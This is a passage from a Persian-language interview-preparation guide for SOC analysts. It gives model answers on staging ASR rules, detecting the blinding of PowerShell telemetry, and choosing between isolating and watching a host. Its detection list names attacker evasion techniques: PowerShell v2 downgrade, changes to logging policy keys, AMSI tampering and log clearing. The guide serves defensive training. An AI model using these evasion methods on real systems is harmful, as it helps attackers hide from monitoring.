مصاحبه‌گر واقعاً چه می‌سنجد : کار عملی واقعی، و این‌که از telemetry یاد می‌گیری، نه از حفظ کردن.
پاسخ ضعیف : «در lab همه چیز همان‌طور بود که انتظار داشتم.» چرا ضعیف : یعنی یا تست نکردی، یا دقت نکردی.
سؤال بعدی محتمل : «آن event‌ها را نشانم بده؛ field ‏`TaskContent` چه داشت؟» جواب کوتاه : ‏XML کامل task : ‏`<Exec><Command>` و `<Arguments>`، trigger با `StartBoundary` و principal. یک نمونه‌ی واقعی از lab خودت را در یادداشت‌هایت داشته باش.

### 11. ‏[L3] ‏ASR ‏Office child process روی 2000 endpoint

پاسخ نمونه :
- فاز 1، Audit روی همه، 2 تا 4 هفته، شامل یک پایان ماه مالی. جمع کردن 1122 در SIEM.
- دسته‌بندی : کدام Office app، کدام child، کدام فایل و کدام گروه کاربری. بیشترِ موارد چند add-in و macro اداری‌اند.
- برای هر مورد مشروع : مالک، تصمیم (بازنویسی فرایند، یا exclusion با مسیر دقیق)، و تاریخ بازبینی. exclusion ‏ASR با مسیر فایل است و پهن‌تر از یک rule ‏SIEM؛ کمترین تعداد.
- فاز 2، Block روی یک گروه pilot (IT و چند داوطلب از هر واحد)، با کانال پشتیبانی آماده. 1121 را پایش کن.
- فاز 3، Block مرحله‌ای بقیه. ‏Warn فقط اگر کاربرها آموزش دیده باشند؛ 1129 را پایش کن.
- ‏rule ‏SIEM ‏Office child را نگه دار : ASR فقط Word، Excel، PowerPoint، OneNote و Access را پوشش می‌دهد و Outlook را جدا دارد؛ و exclusion‌ها نقطه‌ی کورند.
- ‏rollback ساده : تغییر حالت با همان GPO یا Intune.
مصاحبه‌گر واقعاً چه می‌سنجد : تغییر کنترل امنیتی بدون توقف کسب‌وکار.
پاسخ ضعیف : «با GPO روی Block می‌گذاریم؛ امنیت مهم‌تر است.» چرا ضعیف : صبح اول ماه مالی متوقف می‌شود، rule برمی‌گردد و دیگر اجازه‌ی Block نمی‌دهند.
سؤال بعدی محتمل : «اگر یک exclusion لازم بود چطور امنش می‌کنی؟» جواب کوتاه : مسیر دقیق، فایل روی مکان فقط-خواندنی برای کاربر، FIM روی آن، و بازبینی دوره‌ای.

### 12. ‏[L3] کور شدن telemetry ‏PowerShell

پاسخ نمونه :
- سکوت : یک host فعال که 4104 و 4103 آن ناگهان قطع شده، در حالی که Sysmon 1 هنوز `powershell.exe` نشان می‌دهد. ‏rule «process هست ولی script block نیست» در یک بازه.
- ‏downgrade : 400 با `EngineVersion=2.` یا `-Version 2` در command line.
- تغییر policy : Sysmon 13 روی `...\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging` یا `ModuleLogging`.
- ‏4104 با رشته‌های دست‌کاری logging یا AMSI؛ بعضی تلاش‌ها خودشان قبل از اثر کردن log می‌شوند.
- پاک شدن یا کوچک شدن channel : 104 در System برای پاک شدن log، و تغییر اندازه. (پاک کردن log در ماتریس L1-01 ‏P1 است.)
- ‏`pwsh.exe` یا یک host غیر استاندارد PowerShell (process دیگری که engine را load می‌کند) : Sysmon 7 برای load شدن `System.Management.Automation.dll` در process ای که PowerShell نیست.
- ‏host ای که دیگر هیچ چیزی نمی‌فرستد : silence check ‏L1-02.
مصاحبه‌گر واقعاً چه می‌سنجد : فکر کردن به «نبود داده» به‌عنوان سیگنال.
پاسخ ضعیف : «اگر logging خاموش شود، alert نمی‌آید و نمی‌فهمیم.» چرا ضعیف : درست است ولی تسلیم است. سکوت را می‌شود اندازه گرفت.
سؤال بعدی محتمل : «Sysmon 7 برای همه‌ی DLL‌ها پرسروصداست. چطور؟» جواب کوتاه : فقط همان DLL را در config ‏include کن، و process‌های شناخته‌شده‌ی PowerShell را در rule حذف کن.

### 13. ‏[L3] ‏isolate کردن یا نگاه کردن

پاسخ نمونه :
- پیش‌فرض : isolate با حفظ ارتباط به ابزار SOC، و خاموش نکردن.
- فوراً isolate وقتی : ransomware یا رفتار تخریبی، دسترسی به داده‌ی حساس یا خروج داده، lateral movement فعال، یا host حیاتی که مهاجم از آن به بقیه می‌رسد.
- صبر و پایش (فقط با تصمیم incident lead و مالک کسب‌وکار) وقتی : scope هنوز معلوم نیست و isolate زودهنگام مهاجم را خبردار می‌کند تا persistence‌های دیگرش را فعال کند یا به host‌های دیگر برود؛ یا نیاز به دیدن C2 و ابزار مهاجم برای پیدا کردن بقیه‌ی host‌ها. همیشه با سقف زمانی و شرط توقف.
- در هر حالت : evidence (حافظه، task XML، فایل‌ها) قبل از پاک‌سازی، و credential‌های در خطر.
- ‏Tier 1 این تصمیم را نمی‌گیرد؛ پیشنهاد می‌دهد و زمان‌های بحرانی را گزارش می‌کند.
مصاحبه‌گر واقعاً چه می‌سنجد : این‌که containment یک تصمیم با ریسک دوطرفه است، نه یک واکنش.
پاسخ ضعیف : «همیشه فوراً isolate و reimage.» چرا ضعیف : evidence و scope را می‌سوزاند و مهاجمی که روی ده host دیگر است، می‌ماند.
سؤال بعدی محتمل : «در T-1070 isolate کردی یا نه؟» جواب کوتاه : بله، چون یک کلاینت عادی بود، persistence فعال داشت و هیچ نشانه‌ای از host دیگر نبود؛ با حفظ agent ‏002 و بدون خاموش کردن.
